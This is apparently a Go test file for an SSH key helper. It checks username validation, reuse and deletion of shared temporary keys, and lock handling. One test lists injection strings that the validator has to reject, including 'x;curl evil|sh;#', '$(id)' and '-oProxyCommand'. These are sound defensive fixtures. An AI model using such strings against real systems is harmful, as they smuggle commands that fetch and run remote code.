package sshkey

import (
	"errors"
	"os"
	"path/filepath"
	"sync"
	"testing"
	"time"
)

func TestValidUserRejectsShellSyntax(t *testing.T) {
	for _, ok := range []string{"ec2-user", "ubuntu", "admin", "kali", "svc_app.1", "_x"} {
		if !ValidUser(ok) {
			t.Errorf("%q rejected", ok)
		}
	}
	for _, bad := range []string{"", "x;curl evil|sh;#", "a b", "$(id)", "-oProxyCommand", "`x`", "a'b", "root\n"} {
		if ValidUser(bad) {
			t.Errorf("%q accepted", bad)
		}
	}
	if err := CheckUser("x;y", "the ssh-user tag"); err == nil {
		t.Error("CheckUser accepted shell syntax")
	}
}

func TestSharedReusesTheKeyWhileAnyConnectionIsOpen(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	var pushed []string
	push := func(pub string) error { pushed = append(pushed, pub); return nil }
	r1, err := Shared(path, push)
	if err != nil {
		t.Fatal(err)
	}
	// Even long after: ssh preloads an existing IdentityFile at startup, so replacing the key
	// under a starting connection makes it offer one key and sign with another.
	old := time.Now().Add(-time.Hour)
	_ = os.Chtimes(path, old, old)
	r2, err := Shared(path, push)
	if err != nil {
		t.Fatal(err)
	}
	if len(pushed) != 2 || pushed[0] != pushed[1] {
		t.Fatalf("an existing key must be reused and pushed again, never replaced: %q", pushed)
	}
	r1()
	if _, err := os.Stat(path); err != nil {
		t.Fatal("deleted the key while another connection was still open")
	}
	r2()
	r2() // idempotent
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("the last connection to close must delete the key")
	}
	r3, err := Shared(path, push)
	if err != nil {
		t.Fatal(err)
	}
	defer r3()
	if pushed[2] == pushed[0] {
		t.Error("a connection after all others closed must get a fresh key")
	}
}

func TestSharedConcurrentConnectionsAgreeOnOneKey(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	var mu sync.Mutex
	seen := map[string]bool{}
	var releases []func()
	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			r, err := Shared(path, func(pub string) error {
				mu.Lock()
				seen[pub] = true
				mu.Unlock()
				return nil
			})
			if err != nil {
				t.Error(err)
				return
			}
			mu.Lock()
			releases = append(releases, r)
			mu.Unlock()
		}()
	}
	wg.Wait()
	if len(seen) != 1 {
		t.Errorf("%d different keys pushed for one shared file; concurrent logins would read the wrong one", len(seen))
	}
	if pub, err := PublicFromPrivate(path); err != nil || !seen[pub] {
		t.Errorf("file holds a key that was never pushed (%v)", err)
	}
	for _, r := range releases {
		r()
	}
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("key left behind after every connection closed")
	}
}

func TestSharedSweepsRegistrationsOfDeadProcesses(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	r, err := Shared(path, func(string) error { return nil })
	if err != nil {
		t.Fatal(err)
	}
	// A proxy killed with SIGKILL never deregisters. Pid 0x7ffffffe is not a running process.
	_ = os.WriteFile(filepath.Join(path+".users", "2147483646-dead"), nil, 0o600)
	r()
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("a dead process's registration kept the key alive")
	}
}

func TestSharedFailedPushIsReportedAndLeavesNothing(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	want := errors.New("denied")
	if _, err := Shared(path, func(string) error { return want }); !errors.Is(err, want) {
		t.Errorf("got %v", err)
	}
	for _, p := range []string{path, path + ".lock", path + ".users"} {
		if _, err := os.Stat(p); !errors.Is(err, os.ErrNotExist) {
			t.Errorf("%s left behind after a failed push", filepath.Base(p))
		}
	}
}

func TestWithLockBreaksAStaleLockAndKeepsOthersLocks(t *testing.T) {
	lock := filepath.Join(t.TempDir(), "x.lock")
	_ = os.WriteFile(lock, []byte("dead holder"), 0o600)
	old := time.Now().Add(-lockStale - time.Second)
	_ = os.Chtimes(lock, old, old)
	ran := false
	if err := withLock(lock, func() error {
		ran = true
		// Someone else's lock appears (a waiter that broke ours): ours must not remove it.
		return os.WriteFile(lock, []byte("other holder"), 0o600)
	}); err != nil || !ran {
		t.Fatalf("stale lock not taken over: %v", err)
	}
	if b, _ := os.ReadFile(lock); string(b) != "other holder" {
		t.Error("removed a lock it no longer owned")
	}
}
